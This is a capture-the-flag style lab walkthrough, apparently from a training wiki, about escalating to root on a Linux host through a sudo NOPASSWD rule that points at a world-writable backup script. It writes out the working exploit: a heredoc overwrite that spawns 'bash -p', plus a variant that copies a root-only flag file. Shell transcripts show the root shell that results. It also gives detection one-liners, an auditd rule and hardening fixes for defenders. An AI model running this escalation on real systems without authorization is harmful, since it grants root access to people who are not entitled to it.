# C03 · Station B — NOPASSWD on a world-writable script · ★★☆☆

> **Chapter:** [[Chapter-03-Overview]] · **Previous:** [[C03-Station-A-GTFOBins-sudo-find]] · **Next:** [[C03-Station-C-LD_PRELOAD-env_keep]]
> **Host:** `hollow-dmz-01` · **Target script:** `/opt/admin/backup.sh` (root-owned, mode `0777`)
> **In one line:** sudo's rule names a *path*; the file at that path is world-writable, so you rewrite its bytes first and sudo then runs your code as root.

> **Jargon kit — skim this once:**
> - **sudoers rule** — a line in `/etc/sudoers` or a drop-in under `/etc/sudoers.d/` saying *"user X may run command Y as user Z"*.
> - **NOPASSWD** — tag on a sudoers rule meaning *"don't prompt for the caller's password"*. Common for automation.
> - **mode / rwx** — the nine permission characters in `ls -la`. Owner / group / other each get read, write, execute. `0777` = everyone gets all three. `0666` = everyone gets read+write but **not execute**.
> - **execute bit (`x`)** — the kernel refuses to run a file if the executing user's `x` bit isn't set. Even root. Without `x`, you get a misleading "command not found".
> - **heredoc (`<<'EOF'`)** — shell syntax: *"everything up to a line matching `EOF` becomes stdin."* Single-quoting the delimiter (`'EOF'`) suppresses expansion of `$var`, backticks, and `!` inside the body.
> - **TOCTOU** — *time-of-check-to-time-of-use* race, where an attacker swaps a file between a privileged program's check and use. **Not what's happening here** — we write the file first, *then* sudo reads it. There is no race.

Sudo's *rule* is locked down. The *file* the rule points at isn't. Two separate boundaries, and the second one was forgotten.

---

## 1. Mission brief

Hollow's admins added a nightly backup script and a sudoers rule to let an engineer invoke it between runs. Somewhere during a late-night incident the script got `chmod 777`'d "so ops can tweak it too". The rule never noticed. We did.

---

## 2. Recon

List what sudo allows:

```bash
labuser1@hollow-dmz-01:~$ sudo -l
...
(ALL) NOPASSWD: /opt/admin/backup.sh
```

The rule points at a specific script — narrow, specific, "safe"-looking. Check the script itself:

```bash
labuser1@hollow-dmz-01:~$ ls -la /opt/admin/backup.sh
-rwxrwxrwx 1 root root 139 ... /opt/admin/backup.sh
```

Decode the mode characters left-to-right:

| Position | Chars | Meaning |
|---|---|---|
| 1 | `-` | Regular file. |
| 2–4 | `rwx` | Owner (`root`) can read / write / execute. |
| 5–7 | `rwx` | Group (`root`) can read / write / execute. |
| 8–10 | **`rwx`** | **Everyone else — including `labuser1` — can read / write / execute.** |

Mode is `0777`. Owner is root, but *"other"* also has `w` — **we can overwrite the file** without sudo.

Peek at what root currently runs:

```bash
labuser1@hollow-dmz-01:~$ cat /opt/admin/backup.sh
#!/bin/bash
# daily log backup -- runs as root via sudo
/usr/bin/tar czf /opt/backups/logs.tgz /var/log 2>/dev/null
echo "backup complete"
```

A legitimate backup script. Legitimate *for now*.

Audit the sudoers drop-in — just to prove the bug isn't there:

```bash
labuser1@hollow-dmz-01:~$ ls -la /etc/sudoers.d/rtr-b-script
-r--r----- 1 root root 50 ... /etc/sudoers.d/rtr-b-script
```

Mode `0440`, root-owned. Textbook. The sudoers file itself is fine. The bug is in what the rule *references*.

---

## 3. The flaw (one sentence)

The sudoers entry is locked down, but the script it names has mode `0777`, so we can rewrite it before invoking sudo — sudo then reads our bytes and executes them as root.

---

## 4. The exploit — see it first

### The flow

```mermaid
flowchart LR
    A["<b>You run</b><br/>cat &gt; /opt/admin/backup.sh &lt;&lt; EOF"] --> B["<b>File on disk</b><br/>now holds YOUR payload<br/>(owner=root, mode=0777)"]
    B --> C["<b>You run</b><br/>sudo /opt/admin/backup.sh"]
    C --> D{"<b>sudo policy:</b><br/>is this PATH<br/>allowed for labuser1?"}
    D -->|"YES (path match)"| E["<b>sudo</b><br/>setuid(0); setgid(0);<br/>execve('/opt/admin/backup.sh')"]
    E --> F["<b>kernel</b> opens the file<br/>reads bytes AT THIS MOMENT<br/>shebang #!/bin/bash → re-exec bash"]
    F --> G["<b>bash (root)</b><br/>runs YOUR code<br/>line by line"]
    G --> H["<b>root shell</b><br/>lands in your terminal"]
    style B fill:#c0392b,stroke:#e74c3c,stroke-width:3px,color:#ffffff
    style D fill:#f39c12,stroke:#f1c40f,stroke-width:3px,color:#ffffff
    style H fill:#27ae60,stroke:#2ecc71,stroke-width:3px,color:#ffffff
```

> **The key move: sudo checks the *path*, not the *contents*.** The rule says *"labuser1 may run `/opt/admin/backup.sh` as root"*. Sudo has no idea what's inside the file; it just matches the path and hands off to `execve`. The kernel then opens the file *fresh* and reads whatever bytes are on disk at that moment. We write first, sudo reads second — no race, no trick, just a boundary nobody closed.

### Before / after, side-by-side

```bash
# BEFORE — the script does its boring, legitimate job
labuser1@hollow-dmz-01:~$ cat /opt/admin/backup.sh
#!/bin/bash
# daily log backup -- runs as root via sudo
/usr/bin/tar czf /opt/backups/logs.tgz /var/log 2>/dev/null
echo "backup complete"

labuser1@hollow-dmz-01:~$ sudo /opt/admin/backup.sh
backup complete                            # ← root ran the intended script


# AFTER — we overwrite the file (0777 lets us), then sudo re-reads
labuser1@hollow-dmz-01:~$ cat > /opt/admin/backup.sh <<'EOF'
> #!/bin/bash
> /bin/bash -p
> EOF

labuser1@hollow-dmz-01:~$ sudo /opt/admin/backup.sh
root@hollow-dmz-01:/home/labuser1# id
uid=0(root) gid=0(root) groups=0(root)     # ← same sudo command, different bytes, root shell
```

The sudo invocation is identical in both runs. The only thing that changed was the file on disk between calls.

### Full commands

**1. Overwrite the script with a payload.** Mode `0777` means our non-root user holds write permission here:

```bash
cat > /opt/admin/backup.sh <<'EOF'
#!/bin/bash
/bin/bash -p
EOF
```

Token by token:

| Token | What it does |
|---|---|
| `cat > /opt/admin/backup.sh` | Open the file write-only, truncate it, and copy stdin into it. The `0777` mode allows this with no sudo. |
| `<<'EOF'` | Heredoc — everything up to a line that is exactly `EOF` becomes `cat`'s stdin. |
| `'EOF'` (quoted) | Single-quoting the delimiter disables shell expansion inside the body. `$var`, backticks, and `!` pass through literally — useful when your payload contains shell metacharacters. |
| `#!/bin/bash` | Shebang. On `execve`, the kernel reads the first two bytes; `#!` means *"run the named interpreter on this file"*. Without a shebang the kernel would try to parse the file as a native ELF binary and fail. |
| `/bin/bash -p` | The body. `-p` ("privileged") tells bash not to drop effective UID back to the real UID. Belt-and-braces here — sudo has already set both UIDs to `0` — but a good habit from stations where they differ. |

**2. Invoke it through sudo.** Same command the admin intended; different file now:

```bash
sudo /opt/admin/backup.sh
```

What lands:

```
root@hollow-dmz-01:/home/labuser1# id
uid=0(root) gid=0(root) groups=0(root)
root@hollow-dmz-01:/home/labuser1# cat /root/flag.txt
R2R{sud0_rules_rules_everything_around_me}
```

### One-shot variant — no interactive shell

If you only need the flag read, put the read *inside* the payload:

```bash
cat > /opt/admin/backup.sh <<'EOF'
#!/bin/bash
cp /root/flag.txt /tmp/flag && chmod 644 /tmp/flag
EOF
sudo /opt/admin/backup.sh
cat /tmp/flag
```

This is the pattern the self-test uses — it proves root did the read without opening an interactive shell.

---

## 5. Why it works (the mechanic)

**One-line mechanic:** sudo matches on the file's *path*, not on the file's *contents* — so overwriting the file before sudo runs it swaps in your code with the sudoers rule none the wiser.

Four facts stack:

1. **Sudo's policy match is on the file path.** Sudo asks *"is `/opt/admin/backup.sh` an allowed command for labuser1?"*. It does not — and could not — also check *"are the bytes in this file the same ones the admin reviewed?"*.
2. **`execve` opens the file at call time.** The kernel reads the bytes *then*, not at sudoers-definition time. Whatever is on disk at `execve` is what runs.
3. **File-mode checks run against the effective UID.** Sudo set `euid=0` before the `execve`. Root has `r` (owner read) and `x` (owner execute) on the script, so the kernel proceeds.
4. **No race, no TOCTOU.** This isn't a race against sudo — we're not trying to swap the file *between* sudo's check and sudo's use. We write the file **first**, using our own write bit (because 0777 gave write to everyone), then invoke sudo. The file sits on disk with our contents, waiting.

### Timeline

| Time | Who | What |
|-----:|-----|------|
| `T+0` | `labuser1` | `cat > backup.sh … EOF`. File now contains the payload. Sudo is **not involved** yet. |
| `T+1` | `labuser1` | `sudo /opt/admin/backup.sh` |
| `T+1` | sudo | Policy says yes. `setuid(0); setgid(0); execve("/opt/admin/backup.sh", …)` |
| `T+1` | kernel | Opens the file, reads shebang `#!/bin/bash`, re-execs `/bin/bash /opt/admin/backup.sh` |
| `T+1` | `bash` (root) | Opens the file for reading (owner `r`), interprets it line by line. `/bin/bash -p` fires. |
| `T+1` | root shell | Interactive prompt. Flag read trivially. |

This is the **sudo mirror** of [[C02-Station-A-Writable-Cron-Script]]. Same root cause (root runs a file you can write), different trigger (user-invoked sudo vs. the cron daemon's clock).

---

## 6. Pitfalls

### 6a. The `x` bit is load-bearing

The exploit works because the file has owner `x` (root can execute it). Drop `x` and the attack dies: mode `0666` (`rw-rw-rw-`) **cannot be executed by anyone, root included**. The kernel checks execute permission before it will even start the `execve` path for the file.

Watch what happens with no execute bit:

```bash
chmod 0666 /opt/admin/backup.sh
sudo /opt/admin/backup.sh
# sudo: /opt/admin/backup.sh: command not found
```

Sudo reports a misleading "command not found" when the file exists but lacks `x`. If you clone this bug into a lab of your own, use `0777` (or `0766`, or `0775` — anything with owner `x` plus other `w`) on the script.

**`0777` is the admin mistake on this box.** `chmod 777` is the reflexive "make it work for everyone" instinct that's wrong *exactly* because it also grants `w` to other.

### 6b. Use `cat >` with a shebang — not a bare `echo`

`echo payload > script.sh` works for a one-liner, but if the first bytes aren't `#!`, the kernel tries to execute the file as a native ELF binary and fails. Always start with a shebang via `cat > script <<'EOF'`, `tee`, or `printf '#!/bin/bash\n...' > script`.

### 6c. The sudoers file is a red herring

New operators sometimes waste 20 minutes trying to edit `/etc/sudoers.d/rtr-b-script` — it's `0440` root, locked. The sudoers file is *fine*. The vulnerability is in what the rule references. Audit the whole chain, not just the first link.

### 6d. Cleanup after owning the script

The script now contains your payload — subsequent sudo calls will re-trigger it. To restore the original without `make reset-sudo`:

```bash
cat > /opt/admin/backup.sh <<'EOF'
#!/bin/bash
# daily log backup -- runs as root via sudo
/usr/bin/tar czf /opt/backups/logs.tgz /var/log 2>/dev/null
echo "backup complete"
EOF
```

---

## 7. Blue team: detect

Pull every absolute path out of every sudoers rule and flag any that another user can write to:

```bash
awk '/^[a-zA-Z]/ && /NOPASSWD/ {for (i=1; i<=NF; i++) if ($i ~ /^\//) print $i}' \
    /etc/sudoers /etc/sudoers.d/* 2>/dev/null \
  | sort -u \
  | while read -r p; do
      [ -e "$p" ] && find "$p" -perm /022 -printf '[WRITABLE] %M %u:%g %p\n'
    done
```

What each part does:

| Token | Meaning |
|---|---|
| `awk '… if ($i ~ /^\//) print $i'` | For every sudoers line with `NOPASSWD`, print each argument starting with `/` (the command path). |
| `sort -u` | Dedupe repeated paths. |
| `find "$p" -perm /022` | Match if **any** of the group-write / other-write bits is set. (`-perm /mask` is an OR over the bits in the mask.) |

Any `[WRITABLE]` line is a Station B waiting to happen. Wire the one-liner into a nightly compliance scan.

**Runtime watch (auditd):**

```
-w /opt/admin/backup.sh -p wa -k sudo_script_write
```

Fires when anyone writes to or changes attributes on the script. Review hits with `ausearch -k sudo_script_write` — a non-root process touching a root-sudoers'd script is a strong signal, before the follow-up `sudo` ever runs.

---

## 8. Blue team: fix

**Immediate:**

```bash
chown root:root /opt/admin/backup.sh
chmod 0755 /opt/admin/backup.sh        # 0700 if only root ever needs to read it
```

| Command | Final state |
|---|---|
| `chown root:root` | Owner and group both root (already true here; assert anyway). |
| `chmod 0755` | Owner `rwx`, group `r-x`, other `r-x`. Readable and executable by anyone, writable only by root. |

**Structural:**

- **CI / monitoring rule.** Every path in every sudoers command spec must be root-owned and not group- or other-writable. The one-liner in §7 is the whole check.
- **Ship the script via config management.** Scripts under a sudoers rule should ship via Ansible / Chef / Puppet / dpkg, not be edited by hand on the server. Config-management runs re-assert the mode on every pass, so an incident-night `chmod 777` is corrected on the next cycle.
- **Immutable attribute (defence in depth).** `chattr +i /opt/admin/backup.sh` makes the file unmodifiable even by root until `chattr -i` removes it. Useful for scripts that rarely change.

---

## 9. What you learned

- **A sudo rule is a chain of trust.** The sudoers file, the script it names, any binaries that script invokes, the configs those binaries read, the `$PATH` they inherit — every link needs the same locks as the first. Locking the sudoers file and ignoring the rest is a tripwire, not a defence.
- **Script perms matter as much as sudoers perms.** A perfect `0440` sudoers file protecting a `chmod 777` script is a privilege escalation waiting to be enumerated.
- **This is the sudo mirror of a cron bug.** Writable-script-under-privileged-trigger is a *class*, not a one-off: same root cause as [[C02-Station-A-Writable-Cron-Script]], different trigger (user invocation vs. cron tick). Spot the shape on every engagement, not the specific tool.
- **Audit every path in every sudoers rule.** The §7 one-liner is a 10-second check that would have killed this bug when it was planted.
- **TOCTOU doesn't apply here.** You aren't racing anything. The script sits on disk with your bytes; sudo reads it later. That's exactly why writable-script sudo bugs are so reliable in the wild — nothing has to go right, timing-wise.

---

> Next: [[C03-Station-C-LD_PRELOAD-env_keep]] — the sudoers rule is correct, the script is correct, but the **environment** sudo forwards is a code-loading channel.
> Related: [[C02-Station-A-Writable-Cron-Script]] · [[Blue-Team-Playbook]] · [[Glossary]]
